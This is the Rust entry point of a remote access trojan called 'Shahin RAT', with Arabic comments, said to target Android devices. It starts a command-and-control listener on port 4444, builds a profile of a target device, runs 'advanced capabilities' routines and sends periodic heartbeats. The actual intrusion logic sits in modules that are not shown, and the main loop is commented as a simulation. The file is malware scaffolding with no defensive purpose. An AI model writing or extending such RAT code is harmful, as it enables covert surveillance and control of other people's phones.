mod comm_manager;
mod intelligence;
mod advanced;

use comm_manager::CommManager;
use intelligence::IntelligenceCore;
use advanced::AdvancedCapabilities;
use log::info;

#[tokio::main]
async fn main() {
    env_logger::init();
    info!("==========================================");
    info!("      SHAHIN RAT - RUST EDITION            ");
    info!("      Target: Android 17+ | OS: Kali Linux ");
    info!("==========================================");

    // 1. تهيئة الاتصالات
    let comm = CommManager::new("0.0.0.0:4444");
    comm.restore_connection(); // التأكد من الاتصال قبل البدء

    // 2. تهيئة الاستخبارات
    let mut intel = IntelligenceCore::new();
    intel.build_profile("Target_Android_17_001");
    intel.analyze_behavior();

    // 3. تهيئة القدرات المتقدمة
    let mut adv = AdvancedCapabilities::new();
    adv.manage_devices();
    adv.lifecycle_manager();
    adv.update_components();
    adv.restore_state();

    info!("Shahin RAT: All systems operational.");
    info!("Shahin RAT: Starting C2 Listener...");

    // تشغيل السيرفر في خيط منفصل
    tokio::spawn(async move {
        comm.start_listener().await;
    });

    // حلقة رئيسية لمحاكاة التشغيل المستمر
    loop {
        tokio::time::sleep(tokio::time::Duration::from_secs(60)).await;
        info!("Shahin RAT: Heartbeat sent. Monitoring active...");
    }
}

